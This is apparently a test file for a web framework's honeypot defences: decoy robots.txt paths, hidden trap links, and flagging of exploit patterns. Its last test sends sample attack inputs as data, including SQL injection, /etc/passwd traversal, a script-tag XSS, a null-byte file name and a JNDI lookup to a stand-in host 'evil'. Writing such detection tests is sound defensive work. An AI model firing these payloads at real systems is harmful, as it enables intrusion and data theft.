import { test } from "node:test";
import { assert, assertEquals, assertStringIncludes } from "@qino/qino/tests";

import { reports } from "../mod.ts";
import { get, settle, withApp } from "./app.ts";

test("security: betaHoneypots are off by default", () => withApp(async (app) => {
  app.on("route", ({ ctx }) => {
    if (ctx.req.appPath === "page") ctx.res.html.content = "<p>hi</p>";
  });
  const robots = await (await get(app, "1.1.1.1")).text();
  const trap = robots.match(/^Disallow: \/site\/(.+)$/m)?.[1] ?? "";
  assert(/^[\w-]{8}\/$/.test(trap), trap);

  const res = await get(app, "6.6.6.1", trap);
  assertEquals(res.status, 404);

  await get(app, "6.6.6.2", "?q=1%20union%20select%202");
  await settle();
  assertEquals(reports(app).map((r) => r.ip), ["6.6.6.1"]);

  const page = await (await get(app, "1.1.1.2", "page")).text();
  assert(!page.includes(trap), page);
}));

test("security: betaHoneypots serve decoy links, inject HTML decoys, and catch exploit patterns", () => withApp(async (app) => {
  await app.settings.security.betaHoneypots.set(true);
  app.on("route", ({ ctx }) => {
    if (ctx.req.appPath === "page") ctx.res.html.content = "<p>hi</p>";
  });
  const robots = await (await get(app, "1.1.1.1")).text();
  const traps = [...robots.matchAll(/^Disallow: \/site\/(.+)$/gm)].map((m) => m[1]);
  assertEquals(traps.length, 2, robots); // robotsHoneypot's, then the beta one
  const trap = traps[1];
  assert(/^[\w-]{8}\/$/.test(trap), trap);

  // 1. Decoy follow-up page on trap path → following a link hits BLOCK (30 + 30 = 60 ≥ 50).
  const decoyRes = await get(app, "6.6.6.6", trap);
  assertEquals(decoyRes.status, 200);
  const decoyBody = await decoyRes.text();
  const nextPath = decoyBody.match(new RegExp(`href="/site/(${trap}[^"]+)"`))?.[1] ?? "";
  assert(nextPath.startsWith(trap), decoyBody);

  await get(app, "6.6.6.6", nextPath);
  await settle();
  const blocked = await get(app, "6.6.6.6", "");
  assertEquals(blocked.status, 429);
  assertEquals(reports(app).filter((r) => r.ip === "6.6.6.6").map((r) => r.reason), [
    "honeypot: decoy link",
    "honeypot: trap",
  ]);

  // 2. HTML comment and hidden link injected on real HTML responses, each with its own reason.
  const page = await (await get(app, "1.1.1.2", "page")).text();
  assertStringIncludes(page, `<!-- /site/${trap}c/ -->`);
  assertStringIncludes(page, `<style>a[href="/site/${trap}l/"]{display:none!important}</style>`);
  assertStringIncludes(page, `<a href="/site/${trap}l/" rel=nofollow aria-hidden=true tabindex=-1 hidden></a>`);
  await get(app, "6.6.6.4", `${trap}c/`);
  await get(app, "6.6.6.5", `${trap}l/`);
  await settle();
  assertEquals(reports(app).filter((r) => r.ip === "6.6.6.4" || r.ip === "6.6.6.5").map((r) => [r.ip, r.reason]).sort(), [
    ["6.6.6.4", "honeypot: html comment"],
    ["6.6.6.5", "honeypot: hidden link"],
  ]);

  // 3. Exploit patterns in decoded path/query are reported with weight 20; "../" only in the path.
  await get(app, "6.6.6.7", "?q=1%20UNION%20SELECT%20password");
  await get(app, "6.6.6.8", "..%2fetc/passwd");
  await get(app, "6.6.6.9", "?x=<script>alert(1)</script>");
  await get(app, "6.6.6.10", "?q=1+union+select+password");
  await get(app, "6.6.6.11", "?x=${jndi:ldap://evil/a}");
  await get(app, "6.6.6.12", "?f=x%00.png");
  await get(app, "6.6.6.13", "..%2fetc/passwd?%ZZ"); // a malformed query does not hide the path
  await get(app, "6.6.7.1", "?file=../img/x.png");
  await settle();
  const patternReports = reports(app).filter((r) => r.reason.startsWith("suspicious pattern:"));
  assertEquals(patternReports.map((r) => [r.ip, r.weight]).sort(), [
    ["6.6.6.10", 20],
    ["6.6.6.11", 20],
    ["6.6.6.12", 20],
    ["6.6.6.13", 20],
    ["6.6.6.7", 20],
    ["6.6.6.8", 20],
    ["6.6.6.9", 20],
  ]);
}));
